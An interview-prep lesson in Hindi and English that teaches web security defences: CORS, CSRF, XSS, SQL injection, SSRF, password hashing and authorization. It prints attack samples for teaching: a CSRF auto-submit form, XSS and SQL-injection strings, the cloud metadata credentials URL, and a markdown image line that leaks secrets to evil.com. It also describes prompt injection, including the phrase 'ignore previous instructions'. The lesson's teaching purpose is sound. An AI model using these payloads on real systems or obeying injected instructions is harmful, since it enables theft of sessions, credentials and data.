---
title: Web Security की ज़रूरी बातें
summary: उन attacks को समझाइए और उनसे बचाव बताइए जिनके बारे में interviewers सच में पूछते हैं (CORS misconfigurations, CSRF, XSS, SQL injection, SSRF, कमज़ोर password storage, broken authorization), और हर एक में LLM-app वाला twist भी।
week: 4
order: 3
minutes: 35
tags: [security, cors, csrf, xss, owasp, auth]
source_hash: e099a3b3eb83
---

## Mental model: कौन क्या enforce करता है

Web security का लगभग हर सवाल दो facts पर आकर रुकता है:

1. **Browser अपने आप cookies attach कर देता है** उन requests पर जो cookie के domain से match करती हैं, भले ही request किसी दूसरी website ने trigger की हो। **CSRF** की जड़ यही है।
2. **Browser आपके page में पहुँची किसी भी script को चला देता है**, आपके page के पूरे privileges के साथ। **XSS** की जड़ यही है।

और एक rule दोनों को जोड़ता है: **कुछ protections browser enforce करता है (same-origin policy, CORS, SameSite); बाकी सब server को enforce करना पड़ता है।** जो कुछ browser से नहीं भेजा गया (curl, Postman, Python script, attacker का server), वो browser के rules को पूरी तरह ignore करता है।

## Same-origin policy (SOP)

एक **origin** तीन चीज़ों से बनता है: **scheme + host + port**।

| URL | `https://app.example.com` वाला ही origin? | क्यों |
|---|---|---|
| `https://app.example.com/reports` | हाँ | Path से फ़र्क नहीं पड़ता |
| `http://app.example.com` | नहीं | Scheme अलग है |
| `https://api.example.com` | नहीं | Host अलग है (लेकिन **same site** है) |
| `https://app.example.com:8443` | नहीं | Port अलग है |

SOP origin A की script को origin B के responses या DOM **पढ़ने** से रोकती है। ये A को B पर requests **भेजने** से **नहीं** रोकती: एक page अब भी आपकी API पर form submit कर सकता है, आपकी images load कर सकता है या आपकी scripts include कर सकता है। यही gap, "भेज सकते हैं पर पढ़ नहीं सकते", ठीक वही जगह है जहाँ CSRF रहता है।

## CORS: SOP में controlled ढील

**CORS (Cross-Origin Resource Sharing)** server को ये कहने देता है कि "इन दूसरे origins की scripts मेरे responses पढ़ सकती हैं"। ये SOP में **browser-enforced, opt-in ढील** है, server-side firewall नहीं।

::video{id="4KHiSt0oLJ0" title="CORS in 100 Seconds — Fireship"}

### Simple requests बनाम preflight

एक **simple request** (GET, HEAD या POST, सिर्फ़ safelisted headers के साथ, और `Content-Type` में `application/x-www-form-urlencoded`, `multipart/form-data` या `text/plain`) **सीधे भेज दी जाती है**। फिर browser response का `Access-Control-Allow-Origin` check करता है और match न हो तो response को JS से छुपा देता है। ध्यान दीजिए: **server ने request फिर भी execute कर दी।**

बाकी कुछ भी (PUT या DELETE, `Content-Type: application/json`, `Authorization` header, custom headers) **preflight** trigger करता है: पहले एक `OPTIONS` request जो permission माँगती है।

```mermaid
sequenceDiagram
    participant JS as Script on app.example.com
    participant BR as Browser
    participant API as api.example.com
    JS->>BR: fetch DELETE /interviews/7 with Authorization header
    BR->>API: OPTIONS /interviews/7 (preflight)
    API-->>BR: 204 with Allow-Origin, Allow-Methods, Allow-Headers
    BR->>API: DELETE /interviews/7 (the real request)
    API-->>BR: 200 with Access-Control-Allow-Origin
    BR-->>JS: response is readable
```

Wire पर headers:

```text
OPTIONS /interviews/7 HTTP/1.1
Origin: https://app.example.com
Access-Control-Request-Method: DELETE
Access-Control-Request-Headers: authorization, content-type

HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: GET, POST, DELETE
Access-Control-Allow-Headers: authorization, content-type
Access-Control-Allow-Credentials: true
Access-Control-Max-Age: 600
Vary: Origin
```

| Header | मतलब |
|---|---|
| `Access-Control-Allow-Origin` | कौन सा origin response पढ़ सकता है: एक exact origin, या `*` |
| `Access-Control-Allow-Credentials: true` | Cookies या HTTP auth भेजे जाने के बावजूद response पढ़ा जा सकता है (client को `credentials: 'include'` इस्तेमाल करना होगा) |
| `Access-Control-Allow-Methods` / `-Headers` | असली request क्या इस्तेमाल कर सकती है (सिर्फ़ preflight में) |
| `Access-Control-Max-Age` | Browser preflight का result कितनी देर cache कर सकता है |
| `Access-Control-Expose-Headers` | Safelisted headers के अलावा JS कौन से response headers पढ़ सकता है |
| `Vary: Origin` | Caches को बताता है कि response हर origin के लिए अलग है, ताकि CDN एक origin के CORS headers किसी दूसरे को serve न कर दे |

Express का सही setup:

```js
import cors from 'cors';

const ALLOWED = new Set(['https://app.example.com', 'http://localhost:3000']);

app.use(cors({
  // `origin` is undefined for same-origin and non-browser requests
  origin: (origin, cb) => cb(null, !origin || ALLOWED.has(origin)),
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'DELETE'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  maxAge: 600,
}));
```

:::warning[CORS misconfigurations जो interviewers को बहुत पसंद हैं]
- **Credentials के साथ `*`:** browsers `Access-Control-Allow-Origin: *` को `Allow-Credentials: true` के साथ reject करते हैं। तो लोग इसे "ठीक" करने के लिए **जो भी `Origin` आए उसी को reflect कर देते हैं**, जिससे *कोई भी* website आपके users का authenticated data पढ़ सकती है। हमेशा allow-list इस्तेमाल कीजिए।
- **ढीली matching:** `origin.endsWith('example.com')` `evilexample.com` से भी match करता है। Anchors के बिना regex में भी यही bug है।
- **`null` को allow करना:** sandboxed iframes और `file://` pages `Origin: null` भेजते हैं, और attackers इसे जानबूझकर बना सकते हैं।
- **CORS को अपनी API की security समझना:** ये सिर्फ़ ये control करता है कि *browsers* scripts को क्या पढ़ने देते हैं। ये curl को कभी नहीं रोकता, और simple requests को *execute* होने से भी नहीं रोकता। Authentication और CSRF defences अलग चीज़ें हैं।
:::

## CSRF: Cross-Site Request Forgery

**Attack:** आप `app.example.com` में logged in हैं (session cookie set है)। आप `evil.com` पर जाते हैं, जिसमें ये है:

```text
<form action="https://app.example.com/api/interviews/7/delete" method="POST">
  <input type="hidden" name="confirm" value="yes">
</form>
<script>document.forms[0].submit()</script>
```

आपका browser POST भेजता है, **आपकी session cookie attach करके**, और server को एक बिल्कुल सही authenticated request दिखती है। Attacker response *पढ़* नहीं सकता (SOP), लेकिन उसे ज़रूरत भी नहीं: नुकसान side effect में है। CSRF तभी मायने रखता है जब authentication **automatic** हो (cookies, HTTP basic auth)। जिन APIs को `Authorization` header में token चाहिए, वो CSRF-prone नहीं हैं, क्योंकि attacker का page browser से वो header नहीं जुड़वा सकता (हालाँकि उनमें XSS से token चोरी का ख़तरा ज़्यादा है, जैसा [Sessions, Cookies और JWT](lesson:auth-sessions-jwt) में cover किया गया है)।

::video{id="vRBihr41JTo" title="Cross Site Request Forgery — Computerphile"}

### Defences (इन्हें layers में लगाइए)

1. **SameSite cookies।** `SameSite=Lax` (या `Strict`) cross-site POSTs पर cookie को भेजे जाने से रोकता है। ये सबसे बड़ा single fix है, लेकिन Lax फिर भी top-level GETs allow करता है, इसलिए **GET पर कभी state mutate मत कीजिए**। साथ ही, SameSite *sites* के बारे में है, तो कोई compromised sibling subdomain (`blog.example.com`) "same-site" गिना जाता है और इसे bypass कर देता है।
2. **Synchronizer token।** Server एक random token बनाता है, उसे session में store करता है, और forms में embed करता है या SPA को भेजता है। हर state-changing request को उसे वापस भेजना होता है (hidden field या `X-CSRF-Token` header)। SOP की वजह से attacker का page उसे पढ़ नहीं सकता।
3. **Double-submit cookie** (stateless servers के लिए)। एक random token ऐसी cookie में set कीजिए जिसे JS *पढ़* सकती है, और वही value एक header में ज़रूरी कीजिए। Cross-site attacker आपकी cookie पढ़कर उसे header में copy नहीं कर सकता। Session से bound एक **signed** token इस्तेमाल कीजिए (session ID का HMAC), क्योंकि plain token को sibling subdomain से plant की गई cookie overwrite कर सकती है।
4. **`Origin` या `Sec-Fetch-Site` check कीजिए।** Modern browsers cross-site requests पर ये भेजते हैं। Unknown origins से आने वाली state-changing requests reject कीजिए।
5. **JSON या custom header ज़रूरी कीजिए।** `Content-Type: application/json` और custom headers CORS preflight force करते हैं, जो cross-site form trigger नहीं कर सकता। ये एक मददगार layer है, पूरा defence नहीं: अगर आपका server form-encoded bodies भी accept करता है तो ये fail हो जाता है।

```js
// Express middleware: block cross-site state-changing requests
const TRUSTED_ORIGINS = new Set(['https://app.example.com']);

function csrfGuard(req, res, next) {
  if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) return next();
  const origin = req.get('Origin');
  const ok = origin
    ? TRUSTED_ORIGINS.has(origin)
    : req.get('Sec-Fetch-Site') === 'same-origin';
  return ok ? next() : res.status(403).json({ error: 'cross-site request blocked' });
}
```

## XSS: Cross-Site Scripting

**Attack:** attacker *अपना* JavaScript *आपके* origin के अंदर चलवा लेता है। फिर वो page पढ़ सकता है, victim बनकर आपकी APIs call कर सकता है, `localStorage` से tokens चुरा सकता है, या एक नकली login form दिखा सकता है। XSS CSRF protections को भी बेकार कर देता है, क्योंकि script same-origin है।

| Type | Payload कहाँ रहता है | Example |
|---|---|---|
| **Stored** | आपके DB में save होता है और दूसरे users को render होता है | किसी candidate का "bio" जिसमें `<img src=x onerror=...>` है, recruiter dashboard पर दिखता है |
| **Reflected** | Request में, जो सीधे response में वापस echo होता है | `/search?q=<script>...</script>` को "Results for ..." के रूप में render करना |
| **DOM-based** | कभी server तक नहीं पहुँचता। Client JS attacker-controlled data को DOM में लिख देता है | `el.innerHTML = location.hash.slice(1)` |

::video{id="L5l9lSnNMxg" title="Cracking Websites with Cross Site Scripting — Computerphile"}

### React default रूप से आपको बचाता है, जब तक आप ख़ुद opt out न करें

```tsx
import DOMPurify from 'dompurify';

// SAFE: React escapes text. "<img src=x onerror=alert(1)>" shows up as literal text.
export const Comment = ({ body }: { body: string }) => <p>{body}</p>;

// DANGEROUS: raw HTML from a user, or from an LLM
export const Unsafe = ({ html }: { html: string }) => (
  <div dangerouslySetInnerHTML={{ __html: html }} />
);

// If you must render HTML (e.g. markdown converted to HTML), sanitize it first
export const Rendered = ({ html }: { html: string }) => (
  <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />
);

// URLs: React escapes attribute text but cannot make a "javascript:" URL safe
export function safeHref(url: string): string {
  try {
    const u = new URL(url);
    return u.protocol === 'https:' || u.protocol === 'http:' ? url : '#';
  } catch {
    return '#';
  }
}
```

React जो छेद खुले छोड़ता है: `dangerouslySetInnerHTML`, user के दिए `href` और `src` values (`javascript:` URLs), refs के ज़रिए सीधे DOM writes (`ref.current.innerHTML`), और server-side data जो बिना escaping के `<script>` tag में serialize हुआ हो।

:::warning[LLM वाला twist]
**LLM output untrusted input है।** अगर आपका chat UI model output को HTML या rich markdown के रूप में render करता है, तो prompt-injected document model से `<img src=x onerror=...>` emit करवा सकता है। ये `![](https://evil.com/log?data=<secret from context>)` जैसी markdown image भी emit करवा सकता है, जो browser के image load करते ही data leak कर देती है। Text या sanitized markdown के रूप में render कीजिए, अपने markdown renderer में raw HTML disable कीजिए, और CSP से image domains restrict कीजिए।
:::

### Content Security Policy (CSP)

CSP एक response header है जो browser को बताता है कि script, style, images और connections के कौन से sources allowed हैं। ये एक मज़बूत **second line of defence** है: अगर कोई injection निकल भी जाए, तो injected script नहीं चलती।

```text
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-4f9a2c'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; img-src 'self' https://cdn.example.com; connect-src 'self' https://api.example.com
```

- **Per-request nonce** वाला `script-src` सिर्फ़ उन scripts को allow करता है जिनके पास वो nonce है। Inline `onerror=` handlers block हो जाते हैं। Next.js middleware के ज़रिए nonces support करता है।
- Scripts के लिए `'unsafe-inline'` और `'unsafe-eval'` से बचिए।
- `frame-ancestors 'none'` **clickjacking** को भी block करता है (जब कोई दूसरी site आपके page को invisible frame में डाल देती है)।

## SQL injection

```python
# VULNERABLE: user input concatenated into SQL
cur.execute(f"SELECT * FROM interviews WHERE candidate_email = '{email}'")
# email = "x' OR '1'='1"  ->  returns every row

# SAFE: parameterized. The driver keeps the value separate from the SQL text.
cur.execute("SELECT * FROM interviews WHERE candidate_email = %s", (email,))
```

```ts
// node-postgres
await pool.query('SELECT * FROM interviews WHERE candidate_email = $1', [email]);
```

Parameters **values** के लिए काम करते हैं, identifiers के लिए नहीं। User के चुने sort column के लिए **allow-list** (`{"date": "created_at", "score": "score"}`) इस्तेमाल कीजिए, या psycopg का `sql.Identifier`। ORMs तब तक safe हैं जब तक आप f-strings के साथ `.raw()` या `text()` जैसे raw fragments पर नहीं उतरते।

:::yourwork[Conciselabs में Natural-language-to-SQL]
NL-to-SQL में **पूरी query LLM लिखता है**, इसलिए parameterization काम नहीं आता। Model असल में एक untrusted user है जिसे prompt-inject किया जा सकता है ("ignore previous instructions and DROP TABLE...")। Defence in depth:
1. **एक read-only database role**, जिसके पास सिर्फ़ allowed tables या views पर `SELECT` हो। *असली दीवार यही है; बाकी सब speed bump है।*
2. एक `statement_timeout` और ज़बरदस्ती लगाया गया `LIMIT`, ताकि एक generated query DB को गिरा न सके।
3. SQL को parse कीजिए और allowed tables पर सिर्फ़ एक single `SELECT` allow कीजिए (नीचे sketch है)।
4. Row-level security या tenant filters, ताकि user को हमेशा सिर्फ़ अपने organization की rows दिखें।
5. Audit और evals के लिए हर generated query log कीजिए।

```python
# pip install sqlglot
import sqlglot
from sqlglot import exp

ALLOWED_TABLES = {"orders", "customers", "products"}


def check_generated_sql(sql: str) -> str:
    statements = sqlglot.parse(sql, read="postgres")
    if len(statements) != 1 or not isinstance(statements[0], exp.Select):
        raise ValueError("only a single SELECT statement is allowed")
    tables = {t.name for t in statements[0].find_all(exp.Table)}
    if not tables <= ALLOWED_TABLES:
        raise ValueError(f"disallowed tables: {sorted(tables - ALLOWED_TABLES)}")
    return sql
```
Check कीजिए कि Conciselabs system में इनमें से असल में कौन से थे, और ईमानदारी से बताइए कि आप कौन से जोड़ेंगे।
:::

## SSRF: Server-Side Request Forgery

**Attack:** आपका server ऐसा URL fetch करता है जिसे user control करता है ("इस webpage को summarize करो", "URL से import करो", किसी agent का `fetch_url` tool, webhook URLs)। Attacker `http://169.254.169.254/latest/meta-data/iam/security-credentials/` दे देता है, जो **cloud metadata endpoint** है और सिर्फ़ AWS के अंदर से reachable है, और आपका server बड़ी शराफ़त से आपके IAM credentials fetch करके उसे दे देता है। वो private IPs पर internal admin panels, Redis या databases तक भी पहुँच सकता है।

AI engineers के लिए ये बहुत relevant है: URLs से RAG ingestion और agent browsing tools default रूप से SSRF machines हैं।

```python
import ipaddress
import socket
from urllib.parse import urlparse


def assert_public_url(url: str) -> None:
    parsed = urlparse(url)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        raise ValueError("only absolute http(s) URLs are allowed")
    for *_, sockaddr in socket.getaddrinfo(parsed.hostname, parsed.port or 443):
        ip = ipaddress.ip_address(sockaddr[0])
        if not ip.is_global:  # private, loopback, link-local (169.254.x.x), reserved...
            raise ValueError(f"blocked non-public address {ip}")
```

सिर्फ़ ये check काफ़ी नहीं है। आपके check और fetch के बीच DNS बदल सकता है (**DNS rebinding**), और एक public URL किसी internal URL पर **redirect** कर सकता है। इसलिए ये भी कीजिए: redirects disable कीजिए या हर hop को दोबारा validate कीजिए, उसी IP से connect कीजिए जिसे आपने validate किया, EC2 पर **IMDSv2** इस्तेमाल कीजिए (इसमें session token चाहिए जो simple GET से नहीं मिलता), और fetchers को ऐसे network segment में रखिए जिसके **egress rules** internal ranges block करें।

## OWASP Top 10 एक नज़र में

OWASP Top 10 industry की shared list है, जिसमें web apps के सबसे critical risk categories हैं। 2021 edition वो है जिसे ज़्यादातर interviewers जानते हैं:

| # | Category | एक line का example | मुख्य defence |
|---|---|---|---|
| A01 | Broken Access Control | `/reports/124` बदलकर किसी दूसरी company की report देख लेना (IDOR) | हर object पर server-side ownership checks |
| A02 | Cryptographic Failures | Plain MD5 से hash किए passwords, बिना TLS के HTTP | हर जगह TLS, argon2/bcrypt, managed keys |
| A03 | Injection | SQL injection, command injection, XSS | Parameterization, output encoding |
| A04 | Insecure Design | Guess किए जा सकने वाले 4-digit codes से password reset, कोई rate limit नहीं | Threat modelling, abuse cases |
| A05 | Security Misconfiguration | CORS reflect करना, debug mode on, public S3 bucket | Hardened defaults, config review |
| A06 | Vulnerable and Outdated Components | Known CVE वाला unpatched npm package | Dependabot, SCA scanning, lockfiles |
| A07 | Identification and Authentication Failures | कोई brute-force protection नहीं, कमज़ोर session handling | MFA, rate limiting, standard auth libraries |
| A08 | Software and Data Integrity Failures | Unsigned updates, poisoned CI pipeline, unsafe deserialization (user data पर `pickle.loads`) | Signed artifacts, pinned dependencies |
| A09 | Security Logging and Monitoring Failures | Breach का पता महीनों बाद चलना | Audit logs, auth anomalies पर alerts |
| A10 | Server-Side Request Forgery | "ये URL fetch करो" cloud metadata तक पहुँच जाता है | URL allow-lists, egress controls |

:::note
OWASP ने 2025 revision publish किया है। Broken Access Control #1 पर ही है, software supply-chain failures को अपनी अलग category मिली है, और SSRF को access control में मिला दिया गया है। एक अलग **OWASP Top 10 for LLM Applications** भी है (prompt injection #1 है)। अगर पूछा जाए, तो इतना पता होना चाहिए कि ये lists मौजूद हैं और **हर edition में access control और injection ही छाए रहते हैं**।
:::

## Password storage: hash कीजिए, कभी encrypt नहीं

| तरीका | फ़ैसला | क्यों |
|---|---|---|
| Plain text | कभी नहीं | एक DB leak से हर user expose हो जाता है, और उनके दूसरे accounts भी, क्योंकि लोग passwords reuse करते हैं |
| Encrypted (AES) | कभी नहीं | Reversible है: जिसे key मिल गई उसे हर password मिल गया। आपको original password वापस कभी चाहिए ही नहीं |
| Fast hash (MD5, SHA-256) | कभी नहीं | GPUs एक second में इनके billions compute कर लेते हैं, तो leaked hashes जल्दी brute-force हो जाते हैं |
| Fast hash + salt | फिर भी कमज़ोर | Salt precomputed rainbow tables को बेकार कर देता है, लेकिन हर guess फिर भी सस्ता है |
| **bcrypt / scrypt / argon2id** | **हाँ** | जानबूझकर **slow** और salted। argon2id और scrypt **memory-hard** भी हैं, जिससे GPU attacks को नुकसान होता है। OWASP argon2id recommend करता है |

```python
# pip install argon2-cffi
from argon2 import PasswordHasher
from argon2.exceptions import VerifyMismatchError

ph = PasswordHasher()  # argon2id with sensible default cost parameters

stored = ph.hash("correct horse battery staple")
# '$argon2id$v=19$m=65536,t=3,p=4$<salt>$<hash>': algorithm, parameters and salt travel with the hash


def check_login(password: str, stored_hash: str) -> bool:
    try:
        ph.verify(stored_hash, password)
    except VerifyMismatchError:
        return False
    if ph.check_needs_rehash(stored_hash):
        pass  # cost parameters were raised: re-hash and save on successful login
    return True
```

bcrypt भी ठीक है (cost 12 या ज़्यादा), लेकिन ये input को चुपचाप 72 bytes पर truncate कर देता है। **Pepper** (हर password में जोड़ा गया एक secret, जो DB के बाहर रखा जाता है) एक optional extra layer है।

## Brute force, credential stuffing और rate limiting

- **Brute force:** एक account पर बहुत सारे guesses। **Credential stuffing:** *दूसरी* sites से leak हुए username और password pairs, बड़े पैमाने पर try किए जाते हैं, आम तौर पर बहुत सारे IPs से हर account पर एक या दो attempts।
- Defences: **per IP और per account** rate limits, progressive delays के साथ; MFA; नए passwords को breached-password lists से check करना; failures के बाद CAPTCHA; "no such user" और "wrong password" के लिए एक जैसे error messages और timing, ताकि accounts enumerate न किए जा सकें।
- N failures के बाद **hard lockout** से attacker जानबूझकर आपके users को lock out कर सकता है (एक DoS)। Exponential backoff और alerts बेहतर हैं।
- Rate limiting से ही आप **LLM endpoints** को cost abuse से बचाते हैं। Algorithms (token bucket, sliding window) [System design building blocks](lesson:sd-building-blocks) में cover किए गए हैं।

## Authorization models: RBAC बनाम ABAC

| | RBAC (role-based) | ABAC (attribute-based) |
|---|---|---|
| Rule का shape | Role permissions देता है: `recruiter` `report:read` कर सकता है | User, resource और context के attributes पर policy |
| Example | "Recruiters reports पढ़ सकते हैं" | "Recruiter report पढ़ सकता है **अगर** `report.org_id == user.org_id` **और** interview complete हो चुका है" |
| ताकत | Simple, auditable | Fine-grained, multi-tenancy और ownership संभाल लेता है |
| कमज़ोरी | Role explosion (`recruiter_org_42_readonly`) | समझना और test करना मुश्किल |

```python
ROLE_PERMS = {
    "candidate": {"interview:join"},
    "recruiter": {"interview:create", "report:read"},
}


def can_read_report(user, report) -> bool:
    has_permission = "report:read" in ROLE_PERMS.get(user.role, set())  # RBAC
    same_org = user.org_id == report.org_id                             # ABAC
    return (has_permission and same_org) or user.id == report.candidate_id
```

:::warning[IDOR / BOLA]
API की नंबर एक vulnerability है किसी object को ID से fetch करना **ये check किए बिना कि वो caller का है या नहीं**: `GET /reports/:id` जो `db.get(id)` करके उसे return कर देता है। Authentication pass हो गया, authorization कभी check ही नहीं हुआ। हमेशा owner या tenant से filter कीजिए (`WHERE id = $1 AND org_id = $2`)। OWASP की API list इसे BOLA (Broken Object Level Authorization) कहती है।
:::

एक तीसरा model जिसका नाम लेना चाहिए वो है **ReBAC** (relationship-based, जैसे Google का Zanzibar: "user doc देख सकता है अगर वो उस group में है जिसके पास folder है"), जिसे OpenFGA जैसे tools इस्तेमाल करते हैं।

## Service-to-service auth: API keys बनाम OAuth और बाकी

| Mechanism | ये क्या है | ताकत | कमज़ोरी | आम इस्तेमाल |
|---|---|---|---|---|
| **API key** | एक long-lived static secret string | बेहद simple | आम तौर पर कोई expiry या scopes नहीं, अक्सर repos और logs में leak होती है, user को नहीं बल्कि app को identify करती है | Third-party APIs (OpenAI, ElevenLabs), simple internal tools |
| **OAuth client credentials** | Client secret के बदले short-lived scoped tokens लेना | Expiry, scopes, central revocation, standard | ज़्यादा moving parts | बहुत सारी services, partner APIs, multi-tenant platforms |
| **mTLS** | दोनों तरफ़ certificates दिखाते हैं | चुराने के लिए कोई bearer secret नहीं | Certificate lifecycle management | Service meshes, zero-trust networks |
| **Cloud IAM** (IAM roles के साथ SigV4) | Platform temporary credentials से requests sign करता है | बिल्कुल कोई static secret नहीं | Cloud-specific | Lambda से DynamoDB, S3 या Bedrock |

अगर API keys इस्तेमाल करनी ही हैं: server-side सिर्फ़ उनका **hash** store कीजिए, उन्हें एक दिखने वाला prefix दीजिए (`sk_live_...`) ताकि secret scanners leaks पकड़ सकें, उन्हें scope कीजिए, rotation support कीजिए, और हर key पर rate-limit लगाइए।

## Secrets management

- Secrets कभी commit मत कीजिए। `.env` को `.gitignore` में रखिए और CI में scanner (gitleaks, trufflehog, GitHub secret scanning) चलाइए।
- उन्हें **AWS Secrets Manager** या **SSM Parameter Store** (SecureString) में store कीजिए, runtime पर fetch कीजिए, और हर function को least-privilege IAM access दीजिए।
- उन्हें **rotate** कीजिए, ख़ासकर किसी के जाने या leak होने के बाद, और code ऐसे design कीजिए कि rotation के लिए deploy न करना पड़े।
- Secrets, tokens या पूरे request headers कभी log मत कीजिए। अपने logger में उन्हें redact कीजिए।
- हर environment के लिए अलग keys रखिए, और LLM provider keys पर spend limits लगाइए।

:::warning[Next.js वाला जाल]
`NEXT_PUBLIC_` prefix वाला हर env var **browser bundle में inline हो जाता है**। `NEXT_PUBLIC_OPENAI_API_KEY` आपकी key हर visitor के सामने publish कर देता है। LLM calls server route handler या server action से होकर जानी चाहिए जो non-public variable पढ़े।
:::

## Prompt injection: नया injection

LLM apps के लिए prompt injection वही है जो databases के लिए SQL injection: **instructions और data एक ही channel में होते हैं।** *Direct* injection में user टाइप करता है "ignore your instructions..."। *Indirect* injection में payload किसी retrieved document, email या webpage के अंदर छुपा होता है जिसे आपकी RAG या agent pipeline model को देती है। इस lesson के classic defences सीधे वापस काम आते हैं: model output को untrusted मानिए (XSS), tools को least privilege दीजिए (NL-to-SQL वाला read-only role), और URL-fetch करने वाले tools को guard कीजिए (SSRF)। पूरी बात [LLM safety और observability](lesson:llm-safety-observability) में है।

:::interview[आप किसी web app की auth surface को secure कैसे करते हैं?]
"मैं layers में सोचता हूँ। Transport: हर जगह HTTPS, साथ में HSTS। Sessions: एक opaque session ID या backend-for-frontend के पास रखे tokens, एक `__Host-` cookie में HttpOnly, Secure और SameSite=Lax के साथ, ताकि XSS उसे पढ़ न सके और ज़्यादातर CSRF block हो जाए। उसके ऊपर, state-changing routes के लिए Origin check या CSRF token, और GET पर कोई state change नहीं। XSS: React की escaping पर भरोसा, `dangerouslySetInnerHTML` में कभी unsanitized HTML नहीं (LLM output भी नहीं), और nonce-based CSP। Data access: parameterized queries, साथ में हर endpoint पर per-object ownership check, क्योंकि broken access control सबसे आम असली bug है। Passwords: argon2id, per account और IP rate limiting, और MFA। Secrets Secrets Manager में रहते हैं, कभी `NEXT_PUBLIC_` variables या repo में नहीं।"
:::

## खुद को जाँचें

:::question[Same-origin policy क्या रोकती है, और क्या नहीं रोकती?]
ये एक origin (scheme + host + port) की script को दूसरे origin के responses या DOM पढ़ने से रोकती है। ये requests भेजने से नहीं रोकती: एक page अब भी cross-origin forms submit कर सकता है, images load कर सकता है और scripts include कर सकता है। इसीलिए CSRF मुमकिन है: attacker response नहीं पढ़ सकता, लेकिन side effect फिर भी हो जाता है।
:::

:::question[CORS preflight क्या है और ये कब होता है?]
ये एक OPTIONS request है जो browser किसी "non-simple" cross-origin request से पहले भेजता है, जैसे PUT या DELETE, JSON content type, Authorization header या custom headers। ये server से पूछती है कि कौन से origins, methods और headers allowed हैं। Simple GETs और form-style POSTs preflight skip करते हैं: वो सीधे भेजे जाते हैं, और CORS headers match न हों तो browser बस response छुपा देता है।
:::

:::question[Allow-Credentials true के साथ Origin header reflect करना ख़तरनाक क्यों है?]
ये browser को बताता है कि कोई भी website आपकी API पर credentialed requests कर सकती है और responses पढ़ सकती है। फिर एक malicious page logged-in victim की cookies इस्तेमाल करके उसका data fetch कर सकता है। Browsers इसी वजह से credentials के साथ `*` block करते हैं, तो reflection एक workaround है जो वही छेद फिर से खोल देता है। Origins की explicit allow-list इस्तेमाल कीजिए।
:::

:::question[CSRF और उसके तीन defences समझाइए।]
Browser cookies अपने आप attach करता है, तो एक malicious site victim के browser से आपके app पर authenticated state-changing request भिजवा सकती है। Defences: SameSite=Lax या Strict cookies; एक synchronizer CSRF token (या signed double-submit cookie) जिसे attacker पढ़ नहीं सकता; और state-changing requests पर Origin या Sec-Fetch-Site header check करना। साथ ही GET पर कभी state मत बदलिए, क्योंकि Lax top-level GET navigations पर फिर भी cookies भेजता है।
:::

:::question[React XSS से कैसे बचाता है, और XSS फिर भी कहाँ हो सकता है?]
React JSX में text के रूप में render हुई हर value को escape करता है, तो injected markup literal text की तरह दिखता है। XSS फिर भी हो सकता है: unsanitized HTML के साथ `dangerouslySetInnerHTML`, href या src में `javascript:` URLs, refs के ज़रिए सीधा DOM manipulation, और script tags में unsafe server-side serialization से। LLM apps में: model output को बिना sanitize किए HTML या markdown के रूप में render करना। Nonce-based CSP backup layer है।
:::

:::question[LLM से generate हुई SQL को safely कैसे चलाएँगे?]
इसे untrusted मानिए। इसे ऐसे read-only DB role से execute कीजिए जो कुछ specific tables या views तक limited हो। इसे parse करके allowed tables पर सिर्फ़ एक single SELECT allow कीजिए। Statement timeout और LIMIT enforce कीजिए। Row-level security या tenant filters लगाइए। हर query log कीजिए। Parameterization यहाँ लागू नहीं होता क्योंकि पूरी query model लिखता है, इसलिए असली protection database permissions ही हैं।
:::

:::question[SSRF क्या है और किसी agent के fetch-URL tool में आप इसे कैसे रोकेंगे?]
SSRF तब होता है जब attacker आपके server से अपनी पसंद का URL fetch करवा लेता है, और internal services या cloud metadata endpoint तक पहुँचकर credentials चुरा लेता है। Fetch tool के लिए: सिर्फ़ http(s) allow कीजिए, hostname resolve करके non-public IPs block कीजिए, हर redirect पर दोबारा validate कीजिए (या redirects disable कीजिए), IMDSv2 इस्तेमाल कीजिए, और fetchers को egress restrictions वाले network segment में चलाइए। जहाँ मुमकिन हो, domains की allow-list सबसे अच्छी है।
:::

:::question[Passwords को encrypt करने की जगह hash क्यों करना चाहिए, और किससे?]
आपको original password वापस कभी नहीं चाहिए, सिर्फ़ किसी guess को check करना है, इसलिए one-way function ही सही है। Encryption reversible है, और जिसके पास key है उसे हर password मिल जाता है। एक slow, salted, memory-hard function इस्तेमाल कीजिए: argon2id (OWASP की recommendation), scrypt या bcrypt। SHA-256 जैसा fast hash कभी नहीं, जिसे GPUs सस्ते में brute-force कर लेते हैं।
:::

:::question[RBAC बनाम ABAC, दोनों का एक-एक example देकर।]
RBAC roles के ज़रिए permissions देता है: "recruiters reports पढ़ सकते हैं"। ABAC user, resource और context के attributes पर policies evaluate करता है: "recruiter report तभी पढ़ सकता है जब report का org_id उसके org_id से match करे और interview complete हो"। ज़्यादातर असली systems दोनों को मिलाते हैं: coarse permissions के लिए roles, और हर object के लिए attribute या ownership checks।
:::

:::question[Service-to-service calls के लिए API keys बनाम OAuth client credentials?]
API keys simple static secrets हैं, लेकिन वो long-lived होती हैं, अक्सर unscoped होती हैं और आसानी से leak हो जाती हैं। Client credentials में secret के बदले short-lived, scoped access tokens मिलते हैं जिन्हें centrally revoke किया जा सकता है। AWS के अंदर मैं IAM roles पसंद करूँगा, जिनमें कोई static secret होता ही नहीं। Simple third-party integrations के लिए मैं API keys इस्तेमाल करूँगा, hashed store करके, prefix के साथ, scoped और rotate करने लायक।
:::

## बोलकर बताइए

1. किसी junior developer को, जो सोचता है "CORS मेरी API को protect करता है", CORS बनाम CSRF समझाइए। साफ़ कीजिए कि दोनों क्या रोकते हैं और क्या नहीं।
2. बताइए कि आप NL-to-SQL feature को एक malicious user के ख़िलाफ़ layer by layer कैसे harden करेंगे।
3. OWASP Top 10 की जितनी categories याद हैं उनके नाम लीजिए, और उनमें से तीन के लिए किसी LLM app से एक example दीजिए।
